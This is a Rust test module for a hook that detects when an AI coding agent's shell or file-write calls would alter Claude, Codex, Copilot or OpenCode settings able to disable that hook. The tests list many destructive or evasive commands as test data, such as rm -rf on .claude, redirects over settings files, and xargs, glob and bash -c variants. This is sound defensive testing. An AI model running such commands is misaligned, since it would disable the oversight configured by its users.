        assert!(
            p.classify_input(&input).is_empty(),
            "echo with a path positional must not match — head is not in writer_heads"
        );
    }

    #[test]
    fn commands_not_known_to_read_are_unclassified() {
        let p = repo_protected();
        for cmd in [
            "yq -i .a=1 .claude/settings.json",
            "gzip /repo/.claude/settings.json",
            "trash .claude",
            "trash sub/.claude",
            "gzip sub/.claude/settings.json",
            "cd .claude && gzip settings.json",
            "bash -c 'cd .claude && gzip settings.json'",
            "cd \"$X\" && gzip settings.json",
            "gzip .claude/set*",
            "gzip .c*",
            "gzip \"$D/.claude/settings.json\"",
            "ls | xargs -I% gzip .claude/%",
            "echo $(gzip .claude/settings.json)",
            "git -C .claude diff --output=settings.json old",
            "git -C .claude clean -f settings.json",
            "git --work-tree=.claude stash push settings.json",
            "git -C \"$X\" archive -o settings.json HEAD",
            "time -o .claude/settings.json git -C sub fetch-pack",
            "cd .claude && time -o settings.json env -C sub ls",
            "env -C .claude gzip settings.json",
            "ls | xargs -I% time -o .claude/% ls",
        ] {
            let kinds = bash_kinds(&p, cmd);
            assert!(kinds.unclassified(), "{cmd}");
            assert!(kinds.is_empty(), "{cmd}");
        }
        for cmd in [
            "cat .claude/settings.json",
            "gzip .claude/skills/x.md",
            "prettier --write .",
            "prettier --write /repo",
            "gzip ''",
            "gh pr create --body \"see $HOME/.claude/settings.json\"",
            "gh pr create --body 'see /.c* or ? x/.claude/settings.json'",
            "rm .claude/settings.json",
        ] {
            assert!(!bash_kinds(&p, cmd).unclassified(), "{cmd}");
        }
    }

    #[test]
    fn too_many_mentions_count_as_unclassified() {
        let p = repo_protected();
        let cmd = |n: usize| format!("gzip{}", " a".repeat(n));
        assert!(!bash_kinds(&p, &cmd(MAX_MENTIONS)).unclassified());
        assert!(bash_kinds(&p, &cmd(MAX_MENTIONS + 1)).unclassified());
        // Spread over several commands.
        let half = cmd(MAX_MENTIONS / 2 + 1);
        assert!(bash_kinds(&p, &format!("{half}; {half}")).unclassified());
    }

    #[test]
    fn classify_skips_self_positional_for_writer_head() {
        // `rm rm` has a positional that equals the head; the
        // `if a == head { continue; }` branch must skip it so the
        // writer-head literal does not get classified as a destination.
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "Bash".into(),
            tool_input: serde_json::json!({ "command": "rm rm" }),
        };
        // No protected path equals "rm", so the result is empty either
        // way — but the assertion records the intent and stops anyone
        // re-introducing the literal as a candidate.
        assert!(p.classify_input(&input).is_empty());
    }

    use crate::testing::proptest::{protected_kind, richer_hook_input};
    use proptest::prelude::*;

    proptest! {
        // ProtectedKind::as_str is total and the labels are non-empty.
        #[test]
        fn pbt_kind_label_is_non_empty(k in protected_kind()) {
            prop_assert!(!k.as_str().is_empty());
        }

        // An empty ProtectedPaths classifies every input as
        // non-protected. This is the safe-baseline guarantee that
        // self-protection rules rely on when running outside a repo.
        #[test]
        fn pbt_empty_protected_classifies_to_empty(input in richer_hook_input()) {
            let p = ProtectedPaths::default();
            prop_assert!(p.classify_input(&input).is_empty());
        }

        // classify_input must not panic for any well-formed HookInput
        // shape, including arbitrary Bash strings, missing fields, and
        // non-string payload values.
        #[test]
        fn pbt_classify_never_panics(input in richer_hook_input()) {
            let env = MapEnv::new(&[("HOME", "/h")]);
            let cfg = Config::default();
            let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
            let _ = p.classify_input(&input);
        }

        // collect_with_env over an arbitrary HOME / repo path never
        // panics and always yields a `ProtectedPaths` whose lists are
        // sorted-deduplicated invariants.
        //
        // No path is under `/home`: on macOS that is an automounter mount,
        // and looking up random names there made this one test take minutes.
        #[test]
        fn pbt_collect_yields_sorted_dedup_lists(
            home in "/(?:users|h)/[a-z0-9_]{1,8}",
            repo in "/(?:repo|src|users/[a-z]{1,5}/proj)",
        ) {
            let env = MapEnv::new(&[("HOME", home.as_str())]);
            let cfg = Config::default();
            let p = ProtectedPaths::collect_with_env(Some(Path::new(&repo)), &cfg, &env);
            // claude_settings is the only list whose ordering matters
            // for the dedup contract; verify it's sorted and unique.
            let mut sorted = p.claude_settings.clone();
            sorted.sort();
            sorted.dedup();
            prop_assert_eq!(p.claude_settings.clone(), sorted);
            // configs is also sort+dedup'd.
            let mut sorted_cfg = p.configs.clone();
            sorted_cfg.sort();
            sorted_cfg.dedup();
            prop_assert_eq!(p.configs.clone(), sorted_cfg);
        }
    }

    /// A repo outside `$HOME`, in a directory of its own.
    struct Nested {
        _tmp: tempfile::TempDir,
        repo: PathBuf,
        paths: ProtectedPaths,
    }

    impl Nested {
        fn new(files: &[&str]) -> Self {
            let tmp = tempfile::TempDir::new().expect("tempdir");
            let repo = tmp.path().join("up/repo");
            std::fs::create_dir_all(&repo).expect("mkdir");
            for file in files {
                let file = repo.join(file);
                std::fs::create_dir_all(file.parent().expect("parent")).expect("mkdir");
                std::fs::write(file, "{}").expect("write");
            }
            let home = tmp.path().join("home");
            let env = MapEnv::new(&[("HOME", home.to_str().expect("utf-8"))]);
            let paths = ProtectedPaths::collect_with_env(Some(&repo), &Config::default(), &env);
            Self {
                _tmp: tmp,
                repo,
                paths,
            }
        }

        fn kinds(&self, tool: &str, key: &str, value: &str) -> Vec<ProtectedKind> {
            let input = HookInput {
                tool_name: tool.into(),
                tool_input: serde_json::json!({ key: value }),
            };
            self.paths.classify_input(&input).as_slice().to_vec()
        }

        fn write(&self, path: &str) -> Vec<ProtectedKind> {
            self.kinds("Write", "file_path", path)
        }

        fn bash(&self, cmd: &str) -> Vec<ProtectedKind> {
            self.kinds("Bash", "command", cmd)
        }
    }

    const CLAUDE: &[ProtectedKind] = &[ProtectedKind::ClaudeSettings];
    const CODEX: &[ProtectedKind] = &[ProtectedKind::CodexSettings];
    const COPILOT: &[ProtectedKind] = &[ProtectedKind::CopilotSettings];
    const OPENCODE: &[ProtectedKind] = &[ProtectedKind::OpencodeConfig];

    #[test]
    fn settings_that_disable_the_hook_are_matched_anywhere_in_the_repo() {
        let t = Nested::new(&[]);
        let up = t.repo.parent().expect("parent").display().to_string();
        let home = t.repo.join("../../home").display().to_string();
        for (path, want) in [
            (".github/copilot/settings.json", COPILOT),
            (".github/copilot/settings.local.json", COPILOT),
            (&format!("{home}/.copilot/settings.json"), COPILOT),
            ("sub/.claude/settings.json", CLAUDE),
            ("a/b/.claude/settings.local.json", CLAUDE),
            ("sub/.codex/config.toml", CODEX),
            ("sub/.codex/hooks.json", CODEX),
            ("sub/x/../.claude/./settings.json", CLAUDE),
            ("opencode.json", OPENCODE),
            ("opencode.jsonc", OPENCODE),
            (".opencode/opencode.jsonc", OPENCODE),
            ("sub/opencode.json", OPENCODE),
            ("sub/.opencode/opencode.jsonc", OPENCODE),
            // OpenCode reads every directory up to the filesystem root.
            (&format!("{up}/opencode.json"), OPENCODE),
            (&format!("{up}/.opencode/opencode.json"), OPENCODE),
            (&format!("{home}/.config/opencode/opencode.json"), OPENCODE),
            (&format!("{home}/.config/opencode/opencode.jsonc"), OPENCODE),
            // Claude Code and Codex do not.
            (&format!("{up}/.claude/settings.json"), &[]),
            (&format!("{up}/other/.claude/settings.json"), &[]),
            (&format!("{up}/other/opencode.json"), &[]),
            ("sub/.claude/commands/x.md", &[]),
            ("sub/claude/settings.json", &[]),
            ("sub/x.claude/settings.json", &[]),
            ("sub/.codex/notes.md", &[]),
            ("sub/settings.json", &[]),
            ("sub/my-opencode.json", &[]),
            ("sub/.github/copilot/settings.json", &[]),
        ] {
            assert_eq!(t.write(path), want, "{path}");
        }
    }

    #[test]
    fn commands_that_reach_nested_settings_are_matched() {
        let t = Nested::new(&["has/opencode.json", "tpl/.claude/x"]);
        for (cmd, want) in [
            ("rm sub/.claude/settings.json", CLAUDE),
            ("rm -rf sub/.claude", CLAUDE),
            ("mv sub/.codex /tmp/x", CODEX),
            ("cp -r /tmp/.claude sub/", CLAUDE),
            ("cp /tmp/x/* sub/.claude/", CLAUDE),
            ("tar -xf x.tar -C sub/.claude", CLAUDE),
            ("cd sub && echo {} > .claude/settings.json", CLAUDE),
            ("cd sub && echo {} > opencode.json", OPENCODE),
            ("cd $X && echo {} > opencode.json", OPENCODE),
            ("echo {} > $D/sub/.claude/settings.json", CLAUDE),
            ("echo {} > $D/sub/opencode.json", OPENCODE),
            ("git -C sub checkout -- .claude/settings.json", CLAUDE),
            ("git checkout HEAD~1 -- sub/.claude", CLAUDE),
            ("git checkout -- sub", &[]),
            ("git checkout -- .", &[]),
            ("rm sub/.clau*/settings.json", CLAUDE),
            ("rm */.claude/settings.json", CLAUDE),
            ("rm sub/.claude/*.json", CLAUDE),
            ("rm -rf */.cod*", CODEX),
            ("xargs -I% cp x sub/.claude/%", CLAUDE),
            ("rm */opencode.json", OPENCODE),
            ("rm has/*.json", OPENCODE),
            ("rm sub/.opencode/opencode.json*", OPENCODE),
            ("rm */opencode.js*", OPENCODE),
            ("rm ../opencode.js*", OPENCODE),
            ("rm ../.opencode/opencode.js*", OPENCODE),
            ("rm ../other/opencode.js*", &[]),
            ("rm ../other/.opencode/opencode.js*", &[]),
            ("rm ../.claude/settings.js*", &[]),
            ("rm -rf sub/.opencod*", OPENCODE),
            // Nothing says that an OpenCode config is among these.
            ("rm *.json", &[]),
            ("rm sub/*.json", &[]),
            ("rm ../other/.clau*/settings.json", &[]),
            ("rm -rf ../other/.clau*", &[]),
            ("rm sub/.claude/*.md", &[]),
            ("rm sub/.git*/settings.json", &[]),
            // A directory somewhere below may hold settings of its own.
            ("rm -rf sub", &[]),
            ("rm -rf sub/*", &[]),
            ("rm -rf $TMP/.claude", &[]),
            ("rm -rf `mktemp -d`/.claude", &[]),
            ("rm -rf sub/.claude/worktrees", &[]),
            ("ls | xargs -I% rm -rf build/%", &[]),
            ("ls | xargs -I% cp x/% has/%", &[]),
            ("ls | xargs -I% cp x sub/%/settings.json", &[]),
            ("cat sub/.claude/settings.json", &[]),
        ] {
            assert_eq!(t.bash(cmd), want, "{cmd}");
        }
    }

    #[test]
    fn a_glob_asks_about_an_opencode_config_that_exists() {
        let t = Nested::new(&["opencode.json", ".opencode/opencode.jsonc"]);
        for (cmd, want) in [
            ("rm *.json", OPENCODE),
            ("rm .opencode/*.jsonc", OPENCODE),
            ("rm .opencode/*.json", &[]),
            ("ls | xargs -I% cp x/% ./%", &[]),
        ] {
            assert_eq!(t.bash(cmd), want, "{cmd}");
        }
    }

    #[test]
    fn the_opencode_plugin_outranks_the_config_beside_it() {
        let t = Nested::new(&[".opencode/plugins/ptuf.ts"]);
        for cmd in [
            "tar -xf x.tar -C .opencode",
            "rm -rf .opencode",
            "cp -r /tmp/.opencode .",
        ] {
            assert_eq!(t.bash(cmd), [ProtectedKind::OpencodeSettings], "{cmd}");
        }
    }

    #[test]
    fn nested_settings_need_a_repo() {
        let p = ProtectedPaths::default();
        for path in ["/repo/sub/.claude/settings.json", "/repo/sub/opencode.json"] {
            let input = HookInput {
                tool_name: "Write".into(),
                tool_input: serde_json::json!({ "file_path": path }),
            };
            assert!(p.classify_input(&input).is_empty(), "{path}");
        }
    }
}
